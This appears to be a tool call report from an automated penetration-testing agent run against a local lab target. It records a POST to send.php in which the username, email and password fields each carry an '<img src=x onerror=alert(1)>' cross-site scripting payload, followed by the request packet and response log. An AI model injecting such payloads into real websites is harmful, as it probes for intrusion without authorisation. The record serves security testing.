# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-6
- **Identifier**: xss_all_fields_img
- **Call ID**: 3KslyvSu9EddEyQlWaOob7Gnm6b

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: <img src=x onerror=alert(1)>
method: POST
post-params: username=><img src=x onerror=alert(1)>&email=><img src=x onerror=alert(1)>&password=><img src=x onerror=alert(1)>
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32859/send.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32859/send.php)
[info] request packet (404 bytes):
POST /send.php HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 155

username=%3E%3Cimg+src%3Dx+onerror%3Dalert%281%29%3E&email=%3E%3Cimg+src%3Dx+onerror%3Dalert%281%29%3E&password=%3E%3Cimg+src%3Dx+onerror%3Dalert%281%29%3E
[info] remote 127.0.0.1:32859 is open
[info] dns: 105ns, connect: 185.205µs, server: 2.514407ms, total: 4.624317ms
[info] response: HTTP/1.1 302 Found (body size: 18568)
[info] request packet [size:404] saved to /home/djx/yakit-projects/temp/http-request-4001425642.txt
[info] response packet [size:18756] saved to /home/djx/yakit-projects/temp/http-response-4047328095.txt
[info] response packet too large (18756 bytes), skip inline printing, see pattern match results below and saved file
[info] searching keyword pattern: <img src=x onerror=alert(1)>
``````````

## STDERR

(empty)
